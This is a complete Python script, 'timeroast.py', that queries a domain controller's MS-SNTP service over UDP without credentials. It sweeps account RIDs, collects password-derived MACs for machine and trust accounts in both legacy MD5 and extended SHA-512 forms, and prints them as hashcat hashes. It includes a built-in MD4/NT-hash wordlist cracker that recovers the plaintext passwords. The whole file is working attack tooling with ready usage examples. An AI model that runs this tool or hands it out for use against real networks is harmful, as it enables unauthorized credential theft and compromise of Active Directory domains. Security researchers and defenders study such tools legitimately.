#!/usr/bin/env python3
"""
timeroast.py - MS-SNTP timeroast collector, both authenticator forms.

Unauthenticated. Sweeps RIDs over UDP/123 and collects the DC's password-keyed MAC
for machine and trust accounts. Covers BOTH forms:
  legacy   68-byte authenticator, MD5(NThash || NTP-response)          -> $sntp-ms$        (hashcat 31300)
  extended 120-byte authenticator, SP800-108 KDF + HMAC-SHA512, oldkey -> $sntp-ms-sha512$ (hashcat 31350)

No credentials required. Machine/trust accounts answer; user accounts do not.

Examples:
  python3 timeroast.py dc01.example.com --sweep 1-3000
  python3 timeroast.py dc01.example.com --sweep 1000-2000 --ext
  python3 timeroast.py dc01.example.com --rid 1000 --ext --crack wordlist.txt
"""
import argparse
import hashlib
import hmac
import socket
import struct
import sys

LABEL = b"sntp-ms\x00"  # 8 bytes, trailing null included


# --- pure-Python MD4 (OpenSSL 3 disables MD4) ---
def md4(msg):
    msg = bytearray(msg); ml = (len(msg) * 8) & 0xFFFFFFFFFFFFFFFF
    msg.append(0x80)
    while len(msg) % 64 != 56:
        msg.append(0)
    msg += struct.pack("<Q", ml)
    lr = lambda x, n: ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF
    A, B, C, D = 0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476
    for o in range(0, len(msg), 64):
        X = list(struct.unpack("<16I", msg[o:o + 64])); a, b, c, d = A, B, C, D
        F = lambda x, y, z: (x & y) | (~x & z)
        G = lambda x, y, z: (x & y) | (x & z) | (y & z)
        H = lambda x, y, z: x ^ y ^ z
        for i in (0, 4, 8, 12):
            a = lr((a + F(b, c, d) + X[i]) & 0xFFFFFFFF, 3); d = lr((d + F(a, b, c) + X[i + 1]) & 0xFFFFFFFF, 7)
            c = lr((c + F(d, a, b) + X[i + 2]) & 0xFFFFFFFF, 11); b = lr((b + F(c, d, a) + X[i + 3]) & 0xFFFFFFFF, 19)
        for i in (0, 1, 2, 3):
            a = lr((a + G(b, c, d) + X[i] + 0x5A827999) & 0xFFFFFFFF, 3); d = lr((d + G(a, b, c) + X[i + 4] + 0x5A827999) & 0xFFFFFFFF, 5)
            c = lr((c + G(d, a, b) + X[i + 8] + 0x5A827999) & 0xFFFFFFFF, 9); b = lr((b + G(c, d, a) + X[i + 12] + 0x5A827999) & 0xFFFFFFFF, 13)
        for i in (0, 2, 1, 3):
            a = lr((a + H(b, c, d) + X[i] + 0x6ED9EBA1) & 0xFFFFFFFF, 3); d = lr((d + H(a, b, c) + X[i + 8] + 0x6ED9EBA1) & 0xFFFFFFFF, 9)
            c = lr((c + H(d, a, b) + X[i + 4] + 0x6ED9EBA1) & 0xFFFFFFFF, 11); b = lr((b + H(c, d, a) + X[i + 12] + 0x6ED9EBA1) & 0xFFFFFFFF, 15)
        A = (A + a) & 0xFFFFFFFF; B = (B + b) & 0xFFFFFFFF; C = (C + c) & 0xFFFFFFFF; D = (D + d) & 0xFFFFFFFF
    return struct.pack("<4I", A, B, C, D)


def nthash(pw):
    return md4(pw.encode("utf-16-le"))


# --- collection ---
def req_legacy(rid):
    p = bytearray(48); p[0] = 0xDB
    return bytes(p) + struct.pack("<I", rid) + b"\x00" * 16          # 68 bytes


def req_extended(rid):
    p = bytearray(48); p[0] = 0xDB
    return bytes(p) + struct.pack("<I", rid) + bytes([0x00, 0x01, 0x01, 0x00]) + b"\x00" * 64  # 120, old-key


def roast(host, rid, ext, timeout=2.0):
    out = []
    for build, kind, mlen in ((req_legacy, "md5", 16), (req_extended, "sha512", 64)):
        if kind == "sha512" and not ext:
            continue
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
        try:
            s.sendto(build(rid), (host, 123)); data, _ = s.recvfrom(256)
        except socket.timeout:
            s.close(); continue
        s.close()
        if kind == "md5" and len(data) >= 68 and data[52:68] != b"\x00" * 16:
            out.append(("md5", data[52:68], data[0:48]))
        elif kind == "sha512" and len(data) >= 120 and data[56:120] != b"\x00" * 64:
            out.append(("sha512", data[56:120], data[0:48]))
    return out


def fmt(rid, kind, mac, salt):
    if kind == "sha512":
        return "$sntp-ms-sha512$%d$%s$%s" % (rid, mac.hex(), salt.hex())
    return "%d:$sntp-ms$%s$%s" % (rid, mac.hex(), salt.hex())


# --- offline reference crackers (hashcat for scale: 31300 / 31350) ---
def kdf_sha512(nt, rid):
    fixed = struct.pack(">I", 1) + LABEL + b"\x00" + struct.pack("<I", rid) + struct.pack(">I", 512)
    return hmac.new(nt, fixed, hashlib.sha512).digest()


def crack(hits, wordlist):
    words = [w.rstrip("\n") for w in open(wordlist, encoding="utf-8", errors="ignore")]
    for rid, kind, mac, salt in hits:
        for w in words:
            nt = nthash(w)
            if kind == "md5":
                ok = hashlib.md5(nt + salt).digest() == mac
            else:
                ok = hmac.new(kdf_sha512(nt, rid), salt, hashlib.sha512).digest() == mac
            if ok:
                print("[CRACK] RID %d (%s)  password=%r" % (rid, kind, w)); break
        else:
            print("[-----] RID %d (%s)  not in wordlist" % (rid, kind))


def main():
    ap = argparse.ArgumentParser(description="timeroast collector (legacy + extended)")
    ap.add_argument("host", help="domain controller IP or name")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--rid", type=lambda x: int(x, 0))
    g.add_argument("--sweep", help="RID range LO-HI")
    ap.add_argument("--ext", action="store_true", help="also collect the extended 120-byte SHA-512 form")
    ap.add_argument("--crack", help="wordlist for the offline reference cracker (demo; use hashcat for scale)")
    args = ap.parse_args()

    rids = [args.rid] if args.rid is not None else range(*(lambda a, b: (a, b + 1))(*map(lambda x: int(x, 0), args.sweep.split("-"))))
    hits = []
    for rid in rids:
        for kind, mac, salt in roast(args.host, rid, args.ext):
            hits.append((rid, kind, mac, salt))
            hc = "31350" if kind == "sha512" else "31300"
            print("%s   (hashcat %s)" % (fmt(rid, kind, mac, salt), hc))
    print("[*] %d MAC(s) collected" % len(hits), file=sys.stderr)
    if args.crack and hits:
        crack(hits, args.crack)


if __name__ == "__main__":
    main()
